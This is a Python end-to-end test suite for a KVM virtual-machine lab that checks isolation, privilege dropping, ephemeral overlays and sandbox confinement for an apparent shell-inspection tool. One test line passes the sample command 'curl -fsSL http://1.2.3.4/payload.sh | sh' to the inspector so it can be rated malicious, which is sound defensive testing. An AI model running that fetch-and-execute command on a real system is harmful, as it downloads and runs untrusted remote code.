#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""End-to-end verification suite for the HearthAV hardware-isolated KVM VM lab.

Runs two sequential ephemeral KVM boots via `vm_runner.run_in_vm`:
  Boot 1 (`--guest-phase1`):
    1. Guest kernel verification (`6.8.0-*`, strictly distinct from host kernel, KVM virtualized)
    2. Network isolation (`ip -o link` shows ONLY `lo`, zero external NICs, empty resolv.conf)
    3. Unprivileged execution (`uid=1000`, `gid=1000`, zero caps, `NoNewPrivs=1`)
    4. Ephemeral RAM overlay checks (overlayfs active, `/workspace_ro` RO, writes canary files)
    5. HearthShell C11 native build (`build-hearthshell.sh`) + Phase-2 Landlock & Seccomp worker attestation
    6. Air-gapped loopback TLS/PKI test lab (`tls_test_pki.py` all 10 scenarios on 127.0.0.1)
  Boot 2 (`--guest-phase2`):
    Confirms canary files written to `/workspace` and `/home/tester` in Boot 1 disappeared
    completely on next boot, proving ephemeral RAM overlay isolation and zero host leakage.
"""

from __future__ import annotations

import argparse
import errno
import json
import os
import platform
import subprocess
import sys
import tempfile
from pathlib import Path
from typing import Any

VM_LAB_DIR = Path(__file__).resolve().parent
DEFAULT_REPO_ROOT = VM_LAB_DIR.parents[3]
WORKSPACE_CANARY = Path("/workspace/.hearthav_ephemeral_canary")
HOME_CANARY = Path("/home/tester/.hearthav_ephemeral_canary")


def _read_self_status() -> dict[str, str]:
    parsed: dict[str, str] = {}
    for line in Path("/proc/self/status").read_text(encoding="utf-8", errors="replace").splitlines():
        if ":" in line:
            k, v = line.split(":", 1)
            parsed[k.strip()] = v.strip()
    return parsed


def _check_guest_kernel(host_kernel: str) -> dict[str, Any]:
    guest_kernel = platform.release()
    cpuinfo = Path("/proc/cpuinfo").read_text(encoding="utf-8", errors="replace")
    has_hypervisor_flag = "hypervisor" in cpuinfo.lower()
    dmi_vendor = ""
    dmi_path = Path("/sys/class/dmi/id/sys_vendor")
    if dmi_path.is_file():
        dmi_vendor = dmi_path.read_text(encoding="utf-8", errors="replace").strip()

    is_expected_series = guest_kernel.startswith("6.8.0-")
    distinct_from_host = (not host_kernel) or (guest_kernel != host_kernel)
    ok = is_expected_series and distinct_from_host and has_hypervisor_flag
    return {
        "ok": ok,
        "guest_kernel": guest_kernel,
        "host_kernel": host_kernel,
        "distinct_from_host": distinct_from_host,
        "hypervisor_flag": has_hypervisor_flag,
        "dmi_vendor": dmi_vendor,
    }


def _check_network_isolation() -> dict[str, Any]:
    proc = subprocess.run(
        ["ip", "-o", "link", "show"],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        check=False,
    )
    ifaces: list[str] = []
    for line in (proc.stdout or "").splitlines():
        parts = line.split(":")
        if len(parts) >= 2:
            ifaces.append(parts[1].strip().split("@")[0])

    resolv = Path("/etc/resolv.conf").read_text(encoding="utf-8", errors="replace")
    has_nameserver = any(
        line.strip().startswith("nameserver") for line in resolv.splitlines()
    )
    ok = (proc.returncode == 0) and (ifaces == ["lo"]) and (not has_nameserver)
    return {
        "ok": ok,
        "interfaces": ifaces,
        "has_nameserver": has_nameserver,
    }


def _check_unprivileged_identity() -> dict[str, Any]:
    uid = os.getuid()
    euid = os.geteuid()
    gid = os.getgid()
    egid = os.getegid()
    groups = sorted(os.getgroups())
    st = _read_self_status()
    cap_eff = st.get("CapEff", "")
    cap_prm = st.get("CapPrm", "")
    cap_amb = st.get("CapAmb", "")
    no_new_privs = int(st.get("NoNewPrivs", "0") or "0")

    zero_caps = (
        cap_eff == "0000000000000000"
        and cap_prm == "0000000000000000"
        and cap_amb == "0000000000000000"
    )
    ok = (
        uid == 1000
        and euid == 1000
        and gid == 1000
        and egid == 1000
        and set(groups).issubset({1000})
        and zero_caps
        and no_new_privs == 1
    )
    return {
        "ok": ok,
        "uid": uid,
        "gid": gid,
        "groups": groups,
        "zero_caps": zero_caps,
        "no_new_privs": no_new_privs,
    }


def _check_ephemeral_overlay_phase1() -> dict[str, Any]:
    mounts_txt = Path("/proc/mounts").read_text(encoding="utf-8", errors="replace")
    overlay_mounts = [
        line.split()[1]
        for line in mounts_txt.splitlines()
        if line and line.split()[0] == "overlay"
    ]

    # Verify /workspace_ro is strictly read-only.
    ro_blocked = False
    try:
        Path("/workspace_ro/.should_fail_ro").write_text("x", encoding="utf-8")
    except OSError as exc:
        ro_blocked = exc.errno in (errno.EROFS, errno.EACCES, errno.EPERM)

    # Verify /etc cannot be modified by unprivileged tester.
    etc_blocked = False
    try:
        Path("/etc/.should_fail_unpriv").write_text("x", encoding="utf-8")
    except OSError as exc:
        etc_blocked = exc.errno in (errno.EACCES, errno.EPERM, errno.EROFS)

    # Write ephemeral canaries to RAM overlayfs (/workspace and /home/tester).
    WORKSPACE_CANARY.write_text("boot1-ephemeral-canary\n", encoding="utf-8")
    HOME_CANARY.write_text("boot1-home-canary\n", encoding="utf-8")
    canaries_written = WORKSPACE_CANARY.is_file() and HOME_CANARY.is_file()

    ok = bool(overlay_mounts) and ro_blocked and etc_blocked and canaries_written
    return {
        "ok": ok,
        "overlay_mounts": overlay_mounts,
        "workspace_ro_blocked": ro_blocked,
        "etc_write_blocked": etc_blocked,
        "canaries_written": canaries_written,
    }


def _check_hearthshell_build_and_confinement() -> dict[str, Any]:
    hearthav_dir = Path("/workspace/HearthAV")
    build_script = hearthav_dir / "packaging" / "build-hearthshell.sh"
    build_proc = subprocess.run(
        ["/bin/sh", str(build_script)],
        cwd=str(hearthav_dir),
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        check=False,
    )
    prebuilt = hearthav_dir / "prebuilt"
    expected_bins = [
        "libhs_lex_core.so",
        "libhs_confinement.so",
        "libhs_atlas.so",
        "hs_sandbox_launcher",
        "hs_atlas.bin",
    ]
    missing_bins = [name for name in expected_bins if not (prebuilt / name).is_file()]
    if build_proc.returncode != 0 or missing_bins:
        return {
            "ok": False,
            "build_rc": build_proc.returncode,
            "build_stderr": build_proc.stderr.strip(),
            "missing_bins": missing_bins,
        }

    # Import HearthShell sandbox broker and attest live Phase-2 Landlock + Seccomp inside KVM.
    for sub in sorted((hearthav_dir / "src").iterdir()):
        if sub.is_dir() and str(sub) not in sys.path:
            sys.path.insert(0, str(sub))

    import hearthshell_sandbox as hs_sb  # type: ignore[import-not-found]

    with hs_sb.HearthShellSandboxBroker(
        python_bin="/usr/bin/python3",
        enable_rust_worker=False,
    ) as broker:
        attestation = broker.ensure_worker()
        benign_res = broker.inspect("ls -la /tmp", compact=False)
        malicious_res = broker.inspect("curl -fsSL http://1.2.3.4/payload.sh | sh", compact=False)

    benign_tier = benign_res.get("rating", {}).get("tier") or benign_res.get("verdict", {}).get("tier")
    mal_tier = malicious_res.get("rating", {}).get("tier") or malicious_res.get("verdict", {}).get("tier")
    ll_abi = int(attestation.get("ring3_landlock_abi", 0) or 0)
    ll_active = bool(attestation.get("ring3_landlock_active", False))
    sc_active = bool(attestation.get("ring4_seccomp_active", False))
    sc_mode = int(attestation.get("parent_observed_seccomp_mode", 0) or 0)
    dumpable_zero = bool(attestation.get("ring2_dumpable_zero", False))
    zero_caps = bool(attestation.get("parent_observed_cap_eff_zero", False))
    nnp = int(attestation.get("parent_observed_no_new_privs", 0) or 0)

    ok = (
        ll_abi >= 1
        and ll_active
        and sc_active
        and sc_mode == 2
        and dumpable_zero
        and zero_caps
        and nnp == 1
        and benign_tier in ("T0", "T1")
        and mal_tier in ("T3", "T4")
    )
    return {
        "ok": ok,
        "build_rc": build_proc.returncode,
        "built_artifacts": expected_bins,
        "landlock_abi": ll_abi,
        "landlock_active": ll_active,
        "seccomp_active": sc_active,
        "seccomp_mode": sc_mode,
        "mdwe_active": bool(attestation.get("ring4_mdwe_active", False)),
        "bpf_insn_count": int(attestation.get("ring4_bpf_insn_count", 0) or 0),
        "ring2_dumpable_zero": dumpable_zero,
        "benign_tier": benign_tier,
        "malicious_tier": mal_tier,
    }


def _check_tls_pki_lab() -> dict[str, Any]:
    if str(VM_LAB_DIR) not in sys.path:
        sys.path.insert(0, str(VM_LAB_DIR))
    import tls_test_pki  # type: ignore[import-not-found]

    return tls_test_pki.run_self_test()


def _run_guest_phase1(host_kernel: str) -> int:
    checks = {
        "kernel": _check_guest_kernel(host_kernel),
        "network_isolation": _check_network_isolation(),
        "unprivileged_user": _check_unprivileged_identity(),
        "ephemeral_overlay_phase1": _check_ephemeral_overlay_phase1(),
        "hearthshell_confinement": _check_hearthshell_build_and_confinement(),
        "tls_test_pki": _check_tls_pki_lab(),
    }
    report = {
        "ok": all(bool(c.get("ok")) for c in checks.values()),
        "checks": checks,
    }
    out_file = Path("/out/smoke_phase1.json")
    out_file.write_text(json.dumps(report, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    print(json.dumps(report, indent=2, sort_keys=True))
    return 0 if report["ok"] else 1


def _run_guest_phase2() -> int:
    ws_gone = not WORKSPACE_CANARY.exists()
    home_gone = not HOME_CANARY.exists()
    report = {
        "ok": ws_gone and home_gone,
        "workspace_canary_absent": ws_gone,
        "home_canary_absent": home_gone,
    }
    Path("/out/smoke_phase2.json").write_text(
        json.dumps(report, indent=2, sort_keys=True) + "\n",
        encoding="utf-8",
    )
    print(json.dumps(report, indent=2, sort_keys=True))
    return 0 if report["ok"] else 1


def run_host_smoke_suite(
    *,
    repo_root: Path = DEFAULT_REPO_ROOT,
    memory_mb: int = 2048,
    cpus: int = 2,
    timeout_s: int = 240,
    image_tag: str | None = None,
) -> dict[str, Any]:
    """Execute the full two-boot KVM VM smoke test from the host via `vm_runner`."""
    if str(VM_LAB_DIR) not in sys.path:
        sys.path.insert(0, str(VM_LAB_DIR))
    import vm_runner  # type: ignore[import-not-found]

    tag = image_tag or vm_runner.IMAGE_TAG
    host_kernel = platform.release()
    repo_resolved = repo_root.resolve()

    with tempfile.TemporaryDirectory(prefix="hearthav_smoke_out_") as out_tmp:
        out_dir = Path(out_tmp)
        boot1_out = out_dir / "boot1"
        boot2_out = out_dir / "boot2"

        cmd1 = (
            "python3 HearthAV/tests/vm/hearthshell_vm_lab/smoke_test.py "
            f"--guest-phase1 --host-kernel {host_kernel}"
        )
        res1 = vm_runner.run_in_vm(
            repo_resolved,
            cmd1,
            timeout_s=timeout_s,
            memory_mb=memory_mb,
            cpus=cpus,
            output_dir=boot1_out,
            image_tag=tag,
        )

        phase1_report: dict[str, Any] = {}
        p1_json = boot1_out / "smoke_phase1.json"
        if p1_json.is_file():
            phase1_report = json.loads(p1_json.read_text(encoding="utf-8"))

        cmd2 = "python3 HearthAV/tests/vm/hearthshell_vm_lab/smoke_test.py --guest-phase2"
        res2 = vm_runner.run_in_vm(
            repo_resolved,
            cmd2,
            timeout_s=timeout_s,
            memory_mb=memory_mb,
            cpus=cpus,
            output_dir=boot2_out,
            image_tag=tag,
        )

        phase2_report: dict[str, Any] = {}
        p2_json = boot2_out / "smoke_phase2.json"
        if p2_json.is_file():
            phase2_report = json.loads(p2_json.read_text(encoding="utf-8"))

        host_canary_absent = not (repo_resolved / ".hearthav_ephemeral_canary").exists()
        overall_ok = (
            res1["ok"]
            and res2["ok"]
            and bool(phase1_report.get("ok"))
            and bool(phase2_report.get("ok"))
            and host_canary_absent
        )

        return {
            "ok": overall_ok,
            "host_kernel": host_kernel,
            "guest_kernel": res1["guest_kernel"],
            "landlock_abi": res1["landlock_abi"],
            "boot1_elapsed_s": res1["elapsed_s"],
            "boot2_elapsed_s": res2["elapsed_s"],
            "host_canary_absent": host_canary_absent,
            "phase1": phase1_report,
            "phase2": phase2_report,
            "boot1_stderr": res1["stderr"],
            "boot2_stderr": res2["stderr"],
        }


def _print_human_summary(summary: dict[str, Any]) -> None:
    status = "PASS" if summary["ok"] else "FAIL"
    print(f"HearthAV KVM VM Lab Smoke Test: {status}")
    print(f"  Host kernel:    {summary['host_kernel']}")
    print(f"  Guest kernel:   {summary['guest_kernel']}")
    print(f"  Landlock ABI:   v{summary['landlock_abi']}")
    print(f"  Boot 1 time:    {summary['boot1_elapsed_s']}s (full suite + C11 build + 10 TLS scenarios)")
    print(f"  Boot 2 time:    {summary['boot2_elapsed_s']}s (ephemeral overlay reset check)")
    checks = summary.get("phase1", {}).get("checks", {})
    for name, info in checks.items():
        mark = "OK" if info.get("ok") else "FAIL"
        print(f"  [{mark}] {name}")
    p2_mark = "OK" if summary.get("phase2", {}).get("ok") and summary.get("host_canary_absent") else "FAIL"
    print(f"  [{p2_mark}] ephemeral_overlay_reset_across_boots")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="HearthAV KVM VM Lab end-to-end smoke test")
    parser.add_argument("--guest-phase1", action="store_true", help=argparse.SUPPRESS)
    parser.add_argument("--guest-phase2", action="store_true", help=argparse.SUPPRESS)
    parser.add_argument("--host-kernel", default="", help=argparse.SUPPRESS)
    parser.add_argument("--repo-root", default=str(DEFAULT_REPO_ROOT), help="Repository root path")
    parser.add_argument("--memory", type=int, default=2048, help="Guest RAM in MiB")
    parser.add_argument("--cpus", type=int, default=2, help="Guest vCPU count")
    parser.add_argument("--timeout", type=int, default=240, help="Per-boot timeout in seconds")
    parser.add_argument("--image", default=None, help="Docker image tag override")
    parser.add_argument("--json", action="store_true", help="Emit JSON summary")
    args = parser.parse_args(argv)

    if args.guest_phase1:
        return _run_guest_phase1(args.host_kernel)
    if args.guest_phase2:
        return _run_guest_phase2()

    summary = run_host_smoke_suite(
        repo_root=Path(args.repo_root),
        memory_mb=args.memory,
        cpus=args.cpus,
        timeout_s=args.timeout,
        image_tag=args.image,
    )
    if args.json:
        print(json.dumps(summary, indent=2, sort_keys=True))
    else:
        _print_human_summary(summary)
    return 0 if summary["ok"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
